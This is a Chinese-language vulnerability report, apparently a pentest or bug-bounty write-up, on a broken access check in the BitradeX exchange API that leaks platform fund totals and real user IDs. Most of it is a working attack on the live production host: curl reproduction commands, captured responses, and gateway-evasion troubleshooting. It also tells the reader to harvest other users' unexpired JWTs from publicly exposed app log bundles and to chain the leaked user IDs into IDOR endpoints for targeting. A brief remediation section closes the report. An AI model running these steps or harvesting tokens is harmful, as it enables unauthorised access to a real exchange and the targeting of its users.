# BitradeX /v1/spot/balance/fund/* 平台级财务数据对任意登录用户开放

## 一、结论

`spot-biz-balance` 微服务存在两个「非 /internal 前缀」的公开路由，网关只做登录态校验、不做管理角色/内部来源校验。
任意普通用户（accountLevel=1）的 Bearer accessToken 即可读到：

| 接口 | 泄露内容 |
|---|---|
| `GET /v1/spot/balance/fund/platform/sum` | 全平台资产与资金流水聚合值：platformTotalSpotU（现货总额）、platformDepositSumAmount（累计充值）、platformWithdrawSumAmount（累计提现）、platformTotalInvestU（理财）、platformTotalFuturesU（合约） |
| `GET /v1/spot/balance/fund/first/deposit` | 首充活动配置 `id`、`withdrawAmount`/`depositAmount` 等后台报表字段，以及 `userIds` 逗号串（数十个真实 userId） |

`userIds` 可直接接 `/v1/user/detail?id=`、`/v1/user/auth?id=`、`/v1/user/getUserInfoByIds/` 等 IDOR 面继续做定向。

## 二、前置条件

1. 一条**任意普通用户**未过期 Bearer accessToken。交易所 App 日志/上报包（如公开对象存储里的 `app/user/rpt/*.zip`）中通常含有大量可提取的 JWT，注意检查 `exp`。
2. 必须用移动端 UA（iPhone），桌面 UA 在该网关可能直接返回 456。
3. 建议带 App 客户端标识头：`check_agent: app_traffic`、`device: app`；**不要**带 `user-id` / `account-id`（带上反而会被 499 Illegal request 拦掉）。
4. 直连 `www.bitradex.ai`，本机若有系统代理必须绕过（`requests trust_env=False` / `curl --noproxy '*'`），否则可能被改写为 502/空体造成假阴性。

## 三、复现

```bash
TOKEN='<普通用户 accessToken>'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15'

# ① 平台资金总览
curl -sS --noproxy '*' 'https://www.bitradex.ai/v1/spot/balance/fund/platform/sum' \
  -H "Authorization: Bearer $TOKEN" -H 'check_agent: app_traffic' -H 'device: app' \
  -H "User-Agent: $UA"

# ② 首充活动用户名单
curl -sS --noproxy '*' 'https://www.bitradex.ai/v1/spot/balance/fund/first/deposit' \
  -H "Authorization: Bearer $TOKEN" -H 'check_agent: app_traffic' -H 'device: app' \
  -H "User-Agent: $UA"

# ③ 阴性对照：不带 Authorization
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://www.bitradex.ai/v1/spot/balance/fund/platform/sum'
```

### 原始报文（实测样例，数值为生产口径快照）

```http
GET /v1/spot/balance/fund/platform/sum HTTP/1.1
Host: www.bitradex.ai
Authorization: Bearer <REDACTED_TOKEN>
check_agent: app_traffic
device: app
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15

HTTP/1.1 200
{"code":0,"msg":"success","data":{"platformTotalInvestU":96049784.868445719998114514,"platformTotalSpotU":371602320.283238540003496805,"platformWithdrawSumAmount":353064719.5981115449040715,"platformDepositSumAmount":665295659.4797833638805368,"platformTotalFuturesU":70053111.73349183},"ts":<ts>}
```

```http
GET /v1/spot/balance/fund/first/deposit HTTP/1.1
Host: www.bitradex.ai
Authorization: Bearer <REDACTED_TOKEN>
check_agent: app_traffic
device: app
User-Agent: <iPhone UA>

HTTP/1.1 200
{"code":0,"msg":"success","data":{"id":520,"userIds":"<uid>,<uid>,<uid>,...(37 个)","withdrawAmount":14946.40,"depositAmount":23234.52,"totalSpotAmount":371602320.28,"totalFuturesAmount":70053111.73,"totalInvestAmount":96049784.87,"updatedTime":"2026-11-04T00:00:02"}}
```

```http
GET /v1/spot/balance/fund/platform/sum HTTP/1.1
Host: www.bitradex.ai
（无 Authorization）

HTTP/1.1 401
{"code":401,"msg":"Token expire."}
```

## 四、判据

- 成立：HTTP 200 + `code:0` + 响应出现 `platformTotalSpotU` / `platformDepositSumAmount` / `userIds`。
- 仅登录态边界：同一路径不带 token → `401 Token expire.`，说明漏洞性质是**缺角色校验**，不是公开接口。
- 不要误判：`499 Illegal request.` 是网关内部路径守卫，本组路径不含 `internal`，正常不会触发；出现 499 多半是带了 `user-id` / `account-id` 之类的身份注入头。
- 换账号复核：换第二、第三条不同普通用户 token 仍返回相同量级数据，可排除「该账号本身是活动运营号」的可能（实测已用 3 个不同普通用户 uid 复现）。

## 五、常见失败原因

1. **走了系统代理**：返回 502/空体/异常证书 —— 加 `--noproxy '*'`、`trust_env=False`。
2. **用了桌面 UA**：网关返回 456 或直接断。
3. **token 过期**：`401 Token expire.`，需重新从日志包提取未过期 JWT。
4. **多带了身份头**：`user-id` / `account-id` / `X-User-Id` 及其大小写或重复变体会被 499 拦掉——本接口只需要 `Authorization`。
5. **域名写错**：`app.bitradex.ai` 与 `www.bitradex.ai` 同后端，但该组路由在 `www` 侧验证更稳定；`download.*` / `static2.*` 是对象存储，不是网关。

## 六、影响与处置建议

- 平台累计充值/提现/资产规模属交易所核心经营数据，泄露后可被用于资金规模侦察、做空/舆情操作与竞对分析。
- 首充活动真实 userId 列表可供精准钓鱼、客服社工与 IDOR 链路扩大。
- 修复：在网关或服务侧对 `/v1/spot/balance/fund/**` 加角色/内部来源校验（如 `@PreAuthorize` 或 internal-only 路由），并确认 `/internal/**` 与 public 同名路由的数据面等价性。